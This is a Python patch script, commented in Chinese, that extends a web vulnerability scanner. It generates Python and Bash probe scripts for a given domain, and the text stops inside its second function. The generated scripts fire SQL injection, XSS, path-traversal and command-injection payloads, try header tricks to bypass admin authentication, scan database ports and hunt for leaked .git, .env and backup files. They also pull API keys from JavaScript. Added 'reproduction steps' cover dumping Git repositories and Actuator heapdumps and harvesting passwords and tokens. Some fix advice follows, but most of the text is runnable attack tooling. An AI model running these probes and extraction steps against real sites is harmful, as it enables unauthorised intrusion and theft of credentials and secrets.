#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""补丁脚本：增强灴螃蟹.py的脚本保存功能和逆向探测复现步骤"""

import re
import os

FILE_PATH = r"e:\ass\DurianScanner\灴螃蟹.py"

def read_file():
    with open(FILE_PATH, 'r', encoding='utf-8') as f:
        return f.read()

def write_file(content):
    with open(FILE_PATH, 'w', encoding='utf-8') as f:
        f.write(content)

def patch_save_method(content):
    """替换 _save_vuln_scan_scripts 方法"""
    # 定位方法开始
    start_marker = '    def _save_vuln_scan_scripts(self, error_responses, detected_vulns):'
    start_idx = content.find(start_marker)
    if start_idx == -1:
        print("未找到 _save_vuln_scan_scripts 方法")
        return content

    # 找到下一个方法的开始（缩进到4个空格的def）
    rest = content[start_idx + len(start_marker):]
    # 搜索下一个 def xxxx( 在4空格缩进级别
    next_def_match = re.search(r'\n    def \w+\(', rest)
    if not next_def_match:
        print("未找到下一个方法")
        return content

    end_idx = start_idx + len(start_marker) + next_def_match.start()

    new_method = '''    def _save_vuln_scan_scripts(self, error_responses=None, detected_vulns=None):
        """将所有探测结果和脚本保存到文件

        保存内容：
        1. 错误响应反向探测结果和脚本
        2. 权限探测结果和脚本
        3. 后台探测结果和脚本
        4. 数据库探测结果和脚本
        5. 逆向探测结果和脚本
        """
        import os
        from datetime import datetime

        scripts_dir = os.path.join(os.path.dirname(os.path.abspath(__file__)), "vuln_scripts")
        os.makedirs(scripts_dir, exist_ok=True)

        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")

        # 1. 保存完整探测结果JSON
        result_file = os.path.join(scripts_dir, f"scan_{self.domain}_{timestamp}.json")
        scan_data = {
            "scan_time": datetime.now().isoformat(),
            "domain": self.domain,
            "error_responses": error_responses or [],
            "detected_vulnerabilities": detected_vulns or [],
            "auth_scan": self.results.get("auth_scan", {}),
            "admin_panels": self.results.get("admin_panels", []),
            "database_services": self.results.get("database_services", []),
            "reverse_probe": self.results.get("reverse_probe", {}),
            "payloads_used": ERROR_TRIGGER_PAYLOADS
        }

        try:
            with open(result_file, 'w', encoding='utf-8') as f:
                json.dump(scan_data, f, ensure_ascii=False, indent=2)
            self._log(f"探测结果已保存: {result_file}")
        except Exception as e:
            self._log(f"保存探测结果失败: {e}", "ERROR")

        # 2. 生成综合探测脚本 (Python)
        script_file = os.path.join(scripts_dir, f"probe_{self.domain}_{timestamp}.py")

        admin_panels = self.results.get("admin_panels", [])
        db_services = self.results.get("database_services", [])
        reverse_data = self.results.get("reverse_probe", {})

        admin_paths_str = ", ".join(['"' + p["path"] + '"' for p in admin_panels[:20]])
        db_ports_str = ", ".join([str(d.get("port", "N/A")) for d in db_services if d.get("port")])
        leak_paths_str = ", ".join(['"' + l["path"] + '"' for l in reverse_data.get("source_leaks", [])[:15]])
        map_paths_str = ", ".join(['"' + m["path"] + '"' for m in reverse_data.get("source_maps", [])[:10]])
        debug_paths_str = ", ".join(['"' + d["path"] + '"' for d in reverse_data.get("debug_interfaces", [])[:10]])
        backup_paths_str = ", ".join(['"' + b["path"] + '"' for b in reverse_data.get("backup_files", [])[:10]])

        script_lines = [
            '#!/usr/bin/env python3',
            '# -*- coding: utf-8 -*-',
            '"""',
            '================================================================================',
            '灴螃蟹 - 综合漏洞探测脚本',
            f'目标: {self.domain}',
            f'生成时间: {datetime.now().isoformat()}',
            '================================================================================',
            '包含探测模块:',
            '  [1] 错误响应反向探测 (SQL注入、XSS、路径遍历、命令注入、模板注入)',
            '  [2] 权限探测 (未授权访问、Header绕过)',
            '  [3] 后台探测 (管理面板识别)',
            '  [4] 数据库探测 (端口扫描、管理界面)',
            '  [5] 逆向探测 (源码泄露、SourceMap、二进制文件、调试接口、备份文件)',
            '================================================================================',
            '"""',
            '',
            'import requests',
            'import re',
            'import sys',
            'import socket',
            'import json',
            'from concurrent.futures import ThreadPoolExecutor, as_completed',
            '',
            '# 禁用SSL警告',
            'requests.packages.urllib3.disable_warnings()',
            '',
            '# --- 配置 ---',
            f'TARGET = "{self.domain}"',
            'BASE_URL = "http://" + TARGET  # 可根据需要修改为 https',
            '',
            f'detected_admin_panels = [{admin_paths_str}]',
            f'detected_db_ports = [{db_ports_str}]',
            f'detected_leak_paths = [{leak_paths_str}]',
            f'detected_map_paths = [{map_paths_str}]',
            f'detected_debug_paths = [{debug_paths_str}]',
            f'detected_backup_paths = [{backup_paths_str}]',
            '',
            '# --- Payload字典 ---',
            f'ERROR_PAYLOADS = {repr(ERROR_TRIGGER_PAYLOADS)}',
            '',
            '# --- 绕过Header ---',
            'BYPASS_HEADERS = [',
            '    {"X-Original-URL": "/admin"},',
            '    {"X-Rewrite-URL": "/admin"},',
            '    {"X-Forwarded-For": "127.0.0.1"},',
            '    {"X-Real-IP": "127.0.0.1"},',
            '    {"X-Remote-IP": "127.0.0.1"},',
            '    {"X-Client-IP": "127.0.0.1"},',
            '    {"X-Custom-IP-Authorization": "127.0.0.1"},',
            '    {"Client-IP": "127.0.0.1"},',
            '    {"X-Forwarded-Host": "localhost"},',
            '    {"X-HTTP-Host-Override": "localhost"},',
            '    {"X-Remote-User": "admin"},',
            ']',
            '',
            '# --- 数据库端口 ---',
            'DB_PORTS = {',
            '    3306: "MySQL", 3307: "MySQL(Alt)", 5432: "PostgreSQL",',
            '    1433: "MSSQL", 1521: "Oracle", 27017: "MongoDB",',
            '    6379: "Redis", 9200: "Elasticsearch", 11211: "Memcached"',
            '}',
            '',
            'session = requests.Session()',
            'session.verify = False',
            'session.timeout = 10',
            '',
            '# ============================================================',
            '# 模块1: 错误响应反向探测',
            '# ============================================================',
            'def error_probe(endpoint="/", payload_type="sqli"):',
            '    """发送恶意payload触发错误，分析响应"""',
            '    print(f"\\n[错误探测] 端点: {endpoint} | 类型: {payload_type}")',
            '    payloads = ERROR_PAYLOADS.get(payload_type, [])',
            '    findings = []',
            '    for payload in payloads[:3]:',
            '        try:',
            '            url = f"{BASE_URL}{endpoint}?test={requests.utils.quote(payload)}"',
            '            resp = session.get(url, timeout=8, allow_redirects=False)',
            '            if resp.status_code >= 400:',
            '                print(f"  [!] GET {resp.status_code} | {payload[:40]}")',
            '                if re.search(r"SQL syntax|mysql_|ORA-[0-9]|PostgreSQL.*ERROR", resp.text, re.I):',
            '                    print(f"  [!!!] 发现SQL注入错误特征!")',
            '                    findings.append({"type": "SQLi", "url": url, "payload": payload})',
            '                if re.search(r"Traceback|Exception in thread|java\\.lang\\.|Fatal error:", resp.text, re.I):',
            '                    print(f"  [!!!] 发现堆栈跟踪泄露!")',
            '                    findings.append({"type": "StackTrace", "url": url})',
            '                if re.search(r"/var/www/|/home/[^/]+/|[C-Z]:\\\\", resp.text):',
            '                    print(f"  [!!!] 发现路径泄露!")',
            '                    findings.append({"type": "PathDisclosure", "url": url})',
            '            try:',
            '                post_resp = session.post(f"{BASE_URL}{endpoint}", json={"data": payload}, timeout=8)',
            '                if post_resp.status_code >= 400:',
            '                    print(f"  [!] POST {post_resp.status_code} | {payload[:40]}")',
            '            except:',
            '                pass',
            '        except Exception as e:',
            '            print(f"  [-] 请求失败: {e}")',
            '    return findings',
            '',
            '# ============================================================',
            '# 模块2: 权限探测',
            '# ============================================================',
            'def auth_probe(endpoint="/admin"):',
            '    """探测未授权访问和权限绕过"""',
            '    print(f"\\n[权限探测] 端点: {endpoint}")',
            '    url = f"{BASE_URL}{endpoint}"',
            '    try:',
            '        resp = session.get(url, timeout=8, allow_redirects=False)',
            '        print(f"  直接访问: HTTP {resp.status_code}")',
            '        if resp.status_code == 200:',
            '            print(f"  [!!!] 未授权访问! 无需认证即可访问 {endpoint}")',
            '            return True',
            '        if resp.status_code in [401, 403]:',
            '            for header in BYPASS_HEADERS:',
            '                try:',
            '                    bypass_resp = session.get(url, headers=header, timeout=8, allow_redirects=False)',
            '                    hname = list(header.keys())[0]',
            '                    if bypass_resp.status_code == 200:',
            '                        print(f"  [!!!] Header绕过成功! {hname} -> 200 OK")',
            '                        return True',
            '                except:',
            '                    pass',
            '    except Exception as e:',
            '        print(f"  [-] 请求失败: {e}")',
            '    return False',
            '',
            '# ============================================================',
            '# 模块3: 后台探测',
            '# ============================================================',
            'def admin_probe(path="/admin"):',
            '    """探测后台管理面板"""',
            '    print(f"\\n[后台探测] 路径: {path}")',
            '    url = f"{BASE_URL}{path}"',
            '    try:',
            '        resp = session.get(url, timeout=8, allow_redirects=False)',
            '        if resp.status_code in [200, 301, 302, 401, 403]:',
            '            title = re.search(r"<title>(.*?)</title>", resp.text, re.I|re.S)',
            '            title = title.group(1).strip() if title else "N/A"',
            '            print(f"  状态: {resp.status_code} | 标题: {title[:40]}")',
            '            if resp.status_code == 200:',
            '                login_kws = ["login", "admin", "sign in", "密码", "登录", "管理", "后台"]',
            '                is_login = any(kw in title.lower() or kw in resp.text.lower()[:800] for kw in login_kws)',
            '                if is_login:',
            '                    print(f"  [!!!] 发现登录页面!")',
            '            return True',
            '    except Exception as e:',
            '        print(f"  [-] 请求失败: {e}")',
            '    return False',
            '',
            '# ============================================================',
            '# 模块4: 数据库探测',
            '# ============================================================',
            'def db_port_probe(port, db_name):',
            '    try:',
            '        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)',
            '        sock.settimeout(3)',
            '        result = sock.connect_ex((TARGET, port))',
            '        sock.close()',
            '        if result == 0:',
            '            print(f"  [!!!] 端口 {port} 开放 - {db_name}")',
            '            return True',
            '    except:',
            '        pass',
            '    return False',
            '',
            'def db_http_probe(path="/phpmyadmin"):',
            '    """探测数据库管理界面"""',
            '    print(f"\\n[数据库探测] 路径: {path}")',
            '    url = f"{BASE_URL}{path}"',
            '    try:',
            '        resp = session.get(url, timeout=8, allow_redirects=False)',
            '        if resp.status_code in [200, 401]:',
            '            print(f"  [!!!] 发现数据库管理界面: {path} (HTTP {resp.status_code})")',
            '            return True',
            '    except:',
            '        pass',
            '    return False',
            '',
            '# ============================================================',
            '# 模块5: 逆向探测',
            '# ============================================================',
            'def reverse_probe_path(path, category="leak"):',
            '    url = f"{BASE_URL}/{path}"',
            '    try:',
            '        resp = session.get(url, timeout=8, allow_redirects=False)',
            '        if resp.status_code == 200 and len(resp.text) > 0:',
            '            print(f"  [!!!] 发现{category}: {path} ({len(resp.text)} bytes)")',
            '            return True',
            '    except:',
            '        pass',
            '    return False',
            '',
            'def js_secret_probe(js_url):',
            '    try:',
            '        resp = session.get(js_url, timeout=8)',
            '        patterns = {',
            '            "api_key": r\'api[_\\-]?key\\s*[:=]\\s*["\']?[a-zA-Z0-9_-]{16,}\',',
            '            "aws_key": r\'AKIA[0-9A-Z]{16}\',',
            '            "firebase": r\'AIza[0-9A-Za-z_-]{35}\',',
            '            "private_key": r\'-----BEGIN (?:RSA |DSA |EC )?PRIVATE KEY-----\',',
            '        }',
            '        found = False',
            '        for name, pattern in patterns.items():',
            '            if re.search(pattern, resp.text):',
            '                print(f"  [!!!] JS中发现硬编码 {name}: {js_url}")',
            '                found = True',
            '        return found',
            '    except:',
            '        pass',
            '    return False',
            '',
            '# ============================================================',
            '# 主程序',
            '# ============================================================',
            'def main():',
            '    if len(sys.argv) > 1:',
            '        target = sys.argv[1]',
            '    else:',
            '        target = TARGET',
            '    print("="*70)',
            '    print(f"灴螃蟹综合漏洞探测脚本")',
            '    print(f"目标: {target}")',
            '    print("="*70)',
            '    # 模块1: 错误响应探测',
            '    print("\\n" + "="*70)',
            '    print("[模块1] 错误响应反向探测")',
            '    print("="*70)',
            '    for endpoint in ["/", "/api", "/login", "/search"]:',
            '        for ptype in ["sqli", "xss", "path_traversal", "command_injection", "template_injection"]:',
            '            error_probe(endpoint, ptype)',
            '    # 模块2: 权限探测',
            '    print("\\n" + "="*70)',
            '    print("[模块2] 权限探测")',
            '    print("="*70)',
            '    for path in ["/admin", "/api/admin", "/dashboard", "/manage", "/wp-admin"]:',
            '        auth_probe(path)',
            '    # 模块3: 后台探测',
            '    print("\\n" + "="*70)',
            '    print("[模块3] 后台探测")',
            '    print("="*70)',
            '    for path in detected_admin_panels or ["/admin", "/login", "/wp-login.php", "/phpmyadmin"]:',
            '        admin_probe(path)',
            '    # 模块4: 数据库探测',
            '    print("\\n" + "="*70)',
            '    print("[模块4] 数据库探测")',
            '    print("="*70)',
            '    print("[端口扫描]")',
            '    for port, name in DB_PORTS.items():',
            '        db_port_probe(port, name)',
            '    print("\\n[管理界面探测]")',
            '    for path in ["/phpmyadmin", "/pma", "/pgadmin", "/mongo", "/redis", "/elasticsearch"]:',
            '        db_http_probe(path)',
            '    # 模块5: 逆向探测',
            '    print("\\n" + "="*70)',
            '    print("[模块5] 逆向探测")',
            '    print("="*70)',
            '    print("[源码泄露探测]")',
            '    for path in (detected_leak_paths or [".git/config", ".env", "web.config", "config.php"]):',
            '        reverse_probe_path(path, "源码泄露")',
            '    print("\\n[SourceMap探测]")',
            '    for path in (detected_map_paths or ["main.js.map", "app.js.map", "bundle.js.map"]):',
            '        reverse_probe_path(path, "SourceMap")',
            '    print("\\n[调试接口探测]")',
            '    for path in (detected_debug_paths or ["phpinfo.php", "actuator", "debug", "trace.axd"]):',
            '        reverse_probe_path(path, "调试接口")',
            '    print("\\n[备份文件探测]")',
            '    for path in (detected_backup_paths or ["index.php.bak", "config.php~", ".env.save"]):',
            '        reverse_probe_path(path, "备份文件")',
            '    print("\\n" + "="*70)',
            '    print("[+] 所有探测完成")',
            '    print("="*70)',
            '',
            'if __name__ == "__main__":',
            '    main()',
            ''
        ]
        script_content = "\n".join(script_lines)

        try:
            with open(script_file, 'w', encoding='utf-8') as f:
                f.write(script_content)
            self._log(f"综合探测脚本已生成: {script_file}")
        except Exception as e:
            self._log(f"生成探测脚本失败: {e}", "ERROR")

        # 3. 生成Bash快速验证脚本
        bash_script = os.path.join(scripts_dir, f"quick_test_{self.domain}_{timestamp}.sh")

        admin_lines = []
        if admin_panels:
            for p in admin_panels[:10]:
                admin_lines.append(f'    echo "  [+] 测试: {p["path"]}"; curl -s -o /dev/null -w "%{{http_code}}" "$BASE_URL{p["path"]}" | xargs -I{{}} echo "    状态: {{}}"')
        else:
            admin_lines.append('    echo "  [+] 测试: /admin"; curl -s -o /dev/null -w "%{http_code}" "$BASE_URL/admin" | xargs -I{} echo "    状态: {}"')
        admin_loop = "\n".join(admin_lines)

        leak_lines = []
        if reverse_data.get("source_leaks"):
            for l in reverse_data["source_leaks"][:10]:
                leak_lines.append(f'    echo "  [+] 测试: {l["path"]}"; curl -s -o /dev/null -w "%{{http_code}}" "$BASE_URL/{l["path"]}" | xargs -I{{}} echo "    状态: {{}}"')
        else:
            leak_lines.append('    echo "  [+] 测试: .git/config"; curl -s -o /dev/null -w "%{http_code}" "$BASE_URL/.git/config" | xargs -I{} echo "    状态: {}"')
        leak_loop = "\n".join(leak_lines)

        db_lines = []
        if db_services:
            for d in db_services[:8]:
                if d.get("port"):
                    db_lines.append(f'    echo "  [+] 端口: {d.get("port")} ({d.get("type", "Unknown")})"; nc -z -w2 "$TARGET" {d.get("port")} 2>/dev/null && echo "    开放" || echo "    关闭"')
        else:
            db_lines.append('    echo "  [+] 端口: 3306 (MySQL)"; nc -z -w2 "$TARGET" 3306 2>/dev/null && echo "    开放" || echo "    关闭"')
        db_loop = "\n".join(db_lines)

        bash_lines = [
            '#!/bin/bash',
            '# ================================================================================',
            '# 灴螃蟹 - 快速漏洞验证脚本',
            f'# 目标: {self.domain}',
            f'# 生成时间: {datetime.now().isoformat()}',
            '# ================================================================================',
            '',
            f'TARGET="{self.domain}"',
            'BASE_URL="http://$TARGET"',
            '',
            'echo "================================================================================"',
            'echo "  灴螃蟹快速漏洞验证脚本"',
            'echo "  目标: $TARGET"',
            'echo "================================================================================"',
            '',
            '# -- 模块1: 错误响应探测 --',
            'echo ""',
            'echo "【模块1】错误响应反向探测"',
            'echo "--------------------------------------------------------------------------------"',
            'echo "[+] SQL注入错误触发..."',
            'curl -s "$BASE_URL/?test=%27" | grep -iE "sql|mysql|postgresql|oracle|syntax|unclosed" && echo "  [!!!] 发现SQL注入错误特征" || echo "  [-] 未触发SQL错误"',
            '',
            'echo ""',
            'echo "[+] XSS反射测试..."',
            'curl -s "$BASE_URL/?test=%3Cscript%3Ealert(1)%3C%2Fscript%3E" | grep -i "<script>" && echo "  [!!!] 发现XSS反射" || echo "  [-] 未反射XSS payload"',
            '',
            'echo ""',
            'echo "[+] 路径遍历测试..."',
            'curl -s "$BASE_URL/?test=../../../etc/passwd" | grep -iE "root:|bin:|daemon:|nologin" && echo "  [!!!] 发现路径遍历" || echo "  [-] 未读取系统文件"',
            '',
            'echo ""',
            'echo "[+] 命令注入测试..."',
            'curl -s "$BASE_URL/?test=;id" | grep -iE "uid=|gid=|groups=" && echo "  [!!!] 发现命令注入" || echo "  [-] 未执行系统命令"',
            '',
            'echo ""',
            'echo "[+] 模板注入测试..."',
            'curl -s "$BASE_URL/?test=%7B%7B7*7%7D%7D" | grep "49" && echo "  [!!!] 发现模板注入" || echo "  [-] 未触发模板执行"',
            '',
            '# -- 模块2: 权限探测 --',
            'echo ""',
            'echo "【模块2】权限探测"',
            'echo "--------------------------------------------------------------------------------"',
            'echo "[+] Header绕过测试 /admin ..."',
            'curl -s -o /dev/null -w "X-Original-URL: %{http_code}\\n" -H "X-Original-URL: /admin" "$BASE_URL/"',
            'curl -s -o /dev/null -w "X-Forwarded-For: %{http_code}\\n" -H "X-Forwarded-For: 127.0.0.1" "$BASE_URL/admin"',
            'curl -s -o /dev/null -w "X-Real-IP: %{http_code}\\n" -H "X-Real-IP: 127.0.0.1" "$BASE_URL/admin"',
            '',
            '# -- 模块3: 后台探测 --',
            'echo ""',
            'echo "【模块3】后台探测"',
            'echo "--------------------------------------------------------------------------------"',
            admin_loop,
            '',
            '# -- 模块4: 数据库探测 --',
            'echo ""',
            'echo "【模块4】数据库探测"',
            'echo "--------------------------------------------------------------------------------"',
            'echo "[+] 数据库端口扫描..."',
            db_loop,
            '',
            'echo ""',
            'echo "[+] 数据库管理界面探测..."',
            'curl -s -o /dev/null -w "phpMyAdmin: %{http_code}\\n" "$BASE_URL/phpmyadmin"',
            'curl -s -o /dev/null -w "pgAdmin: %{http_code}\\n" "$BASE_URL/pgadmin"',
            'curl -s -o /dev/null -w "Mongo Express: %{http_code}\\n" "$BASE_URL/mongo"',
            'curl -s -o /dev/null -w "Redis Admin: %{http_code}\\n" "$BASE_URL/redis"',
            '',
            '# -- 模块5: 逆向探测 --',
            'echo ""',
            'echo "【模块5】逆向探测"',
            'echo "--------------------------------------------------------------------------------"',
            'echo "[+] 源码泄露探测..."',
            leak_loop,
            '',
            'echo ""',
            'echo "[+] SourceMap探测..."',
            'curl -s -o /dev/null -w "main.js.map: %{http_code}\\n" "$BASE_URL/main.js.map"',
            'curl -s -o /dev/null -w "app.js.map: %{http_code}\\n" "$BASE_URL/app.js.map"',
            'curl -s -o /dev/null -w "bundle.js.map: %{http_code}\\n" "$BASE_URL/bundle.js.map"',
            '',
            'echo ""',
            'echo "[+] 调试接口探测..."',
            'curl -s -o /dev/null -w "phpinfo.php: %{http_code}\\n" "$BASE_URL/phpinfo.php"',
            'curl -s -o /dev/null -w "actuator: %{http_code}\\n" "$BASE_URL/actuator"',
            'curl -s -o /dev/null -w "trace.axd: %{http_code}\\n" "$BASE_URL/trace.axd"',
            '',
            'echo ""',
            'echo "[+] 备份文件探测..."',
            'curl -s -o /dev/null -w "index.php.bak: %{http_code}\\n" "$BASE_URL/index.php.bak"',
            'curl -s -o /dev/null -w "config.php~: %{http_code}\\n" "$BASE_URL/config.php~"',
            'curl -s -o /dev/null -w ".env.save: %{http_code}\\n" "$BASE_URL/.env.save"',
            '',
            'echo ""',
            'echo "[+] JS硬编码密钥探测..."',
            'JS_URLS=$(curl -s "$BASE_URL" | grep -oE \'src="[^"]+\\.js[^"]*"\' | sed \'s/src="//g\' | sed \'s/"//g\' | head -5)',
            'for js in $JS_URLS; do',
            '    if [[ $js == http* ]]; then',
            '        JS_URL="$js"',
            '    elif [[ $js == /* ]]; then',
            '        JS_URL="$BASE_URL$js"',
            '    else',
            '        JS_URL="$BASE_URL/$js"',
            '    fi',
            '    echo "  检查: $JS_URL"',
            '    curl -s "$JS_URL" | grep -iE "api[_-]?key|secret[_-]?key|AKIA|AIza|sk_live_" && echo "    [!!!] 发现硬编码密钥" || echo "    [-] 未发现"',
            'done',
            '',
            'echo ""',
            'echo "================================================================================"',
            'echo "[+] 快速验证完成"',
            'echo "================================================================================"',
            ''
        ]
        bash_content = "\n".join(bash_lines)

        try:
            with open(bash_script, 'w', encoding='utf-8') as f:
                f.write(bash_content)
            self._log(f"Bash验证脚本已生成: {bash_script}")
        except Exception as e:
            self._log(f"生成Bash脚本失败: {e}", "ERROR")

        # 4. 生成独立逆向探测脚本
        if reverse_data.get("total_found", 0) > 0:
            reverse_script = os.path.join(scripts_dir, f"reverse_probe_{self.domain}_{timestamp}.py")
            rp_leaks = repr([l["path"] for l in reverse_data.get("source_leaks", [])])
            rp_maps = repr([m["path"] for m in reverse_data.get("source_maps", [])])
            rp_debugs = repr([d["path"] for d in reverse_data.get("debug_interfaces", [])])
            rp_backups = repr([b["path"] for b in reverse_data.get("backup_files", [])])

            rev_lines = [
                '#!/usr/bin/env python3',
                '# -*- coding: utf-8 -*-',
                '"""',
                '灴螃蟹 - 逆向探测专用脚本',
                f'目标: {self.domain}',
                f'生成时间: {datetime.now().isoformat()}',
                '功能: 源码泄露、SourceMap、二进制文件、调试接口、备份文件、JS密钥探测',
                '"""',
                '',
                'import requests',
                'import re',
                'import sys',
                'from concurrent.futures import ThreadPoolExecutor, as_completed',
                '',
                'requests.packages.urllib3.disable_warnings()',
                '',
                f'TARGET = "{self.domain}"',
                'BASE_URL = "http://" + TARGET',
                '',
                'session = requests.Session()',
                'session.verify = False',
                'session.timeout = 8',
                '',
                f'SOURCE_LEAKS = {rp_leaks}',
                f'SOURCE_MAPS = {rp_maps}',
                f'DEBUG_PATHS = {rp_debugs}',
                f'BACKUP_PATHS = {rp_backups}',
                '',
                'JS_SECRET_PATTERNS = {',
                '    "api_key": r\'api[_\\-]?key\\s*[:=]\\s*["\']?[a-zA-Z0-9_-]{16,}\',',
                '    "secret_key": r\'secret[_\\-]?key\\s*[:=]\\s*["\']?[a-zA-Z0-9_-]{16,}\',',
                '    "access_key": r\'access[_\\-]?key\\s*[:=]\\s*["\']?[a-zA-Z0-9_-]{16,}\',',
                '    "aws_key": r\'AKIA[0-9A-Z]{16}\',',
                '    "firebase": r\'AIza[0-9A-Za-z_-]{35}\',',
                '    "stripe_live": r\'sk_live_[0-9a-zA-Z]{24,}\',',
                '    "private_key": r\'-----BEGIN (?:RSA |DSA |EC )?PRIVATE KEY-----\',',
                '}',
                '',
                'def probe_path(path, category="未知"):',
                '    url = f"{BASE_URL}/{path}"',
                '    try:',
                '        resp = session.get(url, allow_redirects=False)',
                '        if resp.status_code == 200 and len(resp.text) > 0:',
                '            print(f"  [!!!] 发现{category}: {path} ({len(resp.text)} bytes)")',
                '            return True',
                '        elif resp.status_code in [401, 403]:',
                '            print(f"  [!] 受限{category}: {path} (HTTP {resp.status_code})")',
                '            return True',
                '    except Exception as e:',
                '        print(f"  [-] {path} 请求失败: {e}")',
                '    return False',
                '',
                'def probe_js_secrets(js_url):',
                '    try:',
                '        resp = session.get(js_url)',
                '        text = resp.text',
                '        found = False',
                '        for name, pattern in JS_SECRET_PATTERNS.items():',
                '            matches = re.findall(pattern, text, re.IGNORECASE)',
                '            if matches:',
                '                print(f"  [!!!] JS中发现 {name} ({len(matches)}处): {js_url}")',
                '                for m in matches[:2]:',
                '                    print(f"      样本: {str(m)[:60]}")',
                '                found = True',
                '        return found',
                '    except Exception as e:',
                '        print(f"  [-] JS分析失败 {js_url}: {e}")',
                '    return False',
                '',
                'def main():',
                '    print("="*70)',
                '    print(f"灴螃蟹逆向探测脚本 - {TARGET}")',
                '    print("="*70)',
                '    print("\\n[+] 源码泄露探测")',
                '    paths = SOURCE_LEAKS or [".git/config", ".env", "web.config", "config.php", "wp-config.php"]',
                '    for p in paths:',
                '        probe_path(p, "源码泄露")',
                '    print("\\n[+] SourceMap探测")',
                '    maps = SOURCE_MAPS or ["main.js.map", "app.js.map", "bundle.js.map"]',
                '    for m in maps:',
                '        probe_path(m, "SourceMap")',
                '    print("\\n[+] 调试接口探测")',
                '    debugs = DEBUG_PATHS or ["phpinfo.php", "actuator", "debug", "trace.axd", "_profiler"]',
                '    for d in debugs:',
                '        probe_path(d, "调试接口")',
                '    print("\\n[+] 备份文件探测")',
                '    backups = BACKUP_PATHS or ["index.php.bak", "config.php~", ".env.save", "backup.sql"]',
                '    for b in backups:',
                '        probe_path(b, "备份文件")',
                '    print("\\n[+] JS硬编码密钥探测")',
                '    try:',
                '        main_resp = session.get(BASE_URL)',
                '        js_files = re.findall(r\'src=["\']([^"\']+\\.js[^"\']*)["\']\', main_resp.text)',
                '        for js_path in js_files[:10]:',
                '            if js_path.startswith("http"):',
                '                js_url = js_path',
                '            elif js_path.startswith("/"):',
                '                js_url = f"{BASE_URL}{js_path}"',
                '            else:',
                '                js_url = f"{BASE_URL}/{js_path}"',
                '            probe_js_secrets(js_url)',
                '    except Exception as e:',
                '        print(f"[-] 主页请求失败: {e}")',
                '    print("\\n" + "="*70)',
                '    print("[+] 逆向探测完成")',
                '    print("="*70)',
                '',
                'if __name__ == "__main__":',
                '    main()',
                ''
            ]
            reverse_content = "\n".join(rev_lines)

            try:
                with open(reverse_script, 'w', encoding='utf-8') as f:
                    f.write(reverse_content)
                self._log(f"逆向探测脚本已生成: {reverse_script}")
            except Exception as e:
                self._log(f"生成逆向脚本失败: {e}", "ERROR")
'''

    before = content[:start_idx]
    after = content[end_idx:]
    return before + new_method + after

def patch_exploit_steps(content):
    """在 generate_exploit_steps 中添加逆向探测的复现步骤"""
    # 在 Information Disclosure 通用处理之前添加逆向探测的步骤
    marker = '            # ───── Information Disclosure ─────\n            elif "Information Disclosure" in vtype or "Stack Trace" in vtype:'
    if marker not in content:
        print("未找到 Information Disclosure 标记")
        return content

    new_section = '''            # ───── Reverse Engineering / Source Code Leakage ─────
            elif "Source Code Leakage" in vtype or "Source Map" in vtype or "Binary File" in vtype or "Backup File" in vtype or "Hardcoded Secret" in vtype or "Debug Interface" in vtype:
                step += f"""
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
工具准备:
  - GitDumper / git-dumper (Git仓库提取)
  - svn-extractor (SVN仓库提取)
  - sourcemapper (SourceMap还原)
  - jd-gui / JADX (Java反编译)
  - IDA Pro / Ghidra (二进制逆向)
  - curl / wget (文件下载)
  - ripgrep / grep (密钥搜索)
  - 浏览器开发者工具

复现步骤:
  1. 【直接访问泄露文件】
     → 浏览器访问: {url}
     → curl下载: curl -s "{url}" -o leaked_file

  2. 【Git仓库提取】(如.git/config泄露)
     $ git-dumper {url.rsplit('/', 1)[0] if '/' in url else url} ./repo_dump
     $ cd repo_dump && git log --oneline -10
     $ git show HEAD  # 查看最新提交内容

  3. 【SVN仓库提取】
     $ svn-extractor {url.rsplit('/', 1)[0] if '/' in url else url}
     # 或使用wget递归下载
     $ wget -r -np {url.rsplit('/', 1)[0] if '/' in url else url}

  4. 【SourceMap还原源码】
     $ npm install -g sourcemapper
     $ sourcemapper -u {url} -o ./reconstructed_source
     # 或手动解析: curl {url} | python -m json.tool | head -50

  5. 【二进制文件分析】(jar/war/class/apk)
     # JAR/WAR反编译
     $ jd-gui app.jar
     # 或命令行提取
     $ unzip app.jar -d jar_extracted
     $ find jar_extracted -name "*.class" | head -10

     # APK反编译
     $ apktool d app.apk -o apk_decompiled
     $ jadx -d apk_source app.apk

     # DLL/EXE分析
     $ strings app.dll | grep -iE "password|secret|key|token|api"
     $ ildasm app.dll /out=app.il

  6. 【备份文件内容查看】
     $ file leaked_file  # 判断文件类型
     $ strings leaked_file | grep -iE "password|secret|key|api|config"
     $ cat leaked_file | head -100

  7. 【调试接口信息提取】
     # Spring Boot Actuator
     $ curl -s "{url.rsplit('/', 1)[0] if '/' in url else url}/actuator/env" | python -m json.tool
     $ curl -s "{url.rsplit('/', 1)[0] if '/' in url else url}/actuator/heapdump" -o heapdump.hprof

     # PHPInfo
     $ curl -s "{url}" | grep -iE "document_root|system|extension|php.ini|configuration"

     # ELMAH / Trace
     $ curl -s "{url}" | grep -iE "error|exception|password|connectionstring"

  8. 【JS硬编码密钥提取】
     $ curl -s "{url}" | grep -oE "api[_-]?key[^\\s\"']{20,}"
     $ curl -s "{url}" | grep -oE "AKIA[0-9A-Z]{16}"
     $ curl -s "{url}" | grep -oE "AIza[0-9A-Za-z_-]{35}"
     $ curl -s "{url}" | grep -oE "sk_live_[0-9a-zA-Z]{24,}"

  9. 【环境变量文件分析】
     $ curl -s "{url}" | grep -v "^#" | grep -E "=.+"
     # 重点查找: DATABASE_URL, SECRET_KEY, API_KEY, PASSWORD, TOKEN

  10. 【配置文件敏感信息】
     $ curl -s "{url}" | grep -iE "password|secret|key|token|credential|auth"

修复建议:
  ✓ 删除或禁止访问 .git、.svn、.hg 目录
  ✓ 禁止生产环境输出 SourceMap 文件
  ✓ 删除所有备份文件、临时文件、开发配置文件
  ✓ 关闭调试模式，禁用 phpinfo、actuator 等调试接口
  ✓ 将敏感配置移出代码仓库，使用环境变量或密钥管理服务
  ✓ 前端代码中禁止硬编码 API Key、密钥、密码
  ✓ 使用 .gitignore 排除敏感文件
  ✓ 部署前清理开发依赖和配置文件
  ✓ 对二进制文件进行混淆/加固处理
  ✓ 配置Web服务器禁止访问敏感路径
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
"""
            # ───── Information Disclosure ─────
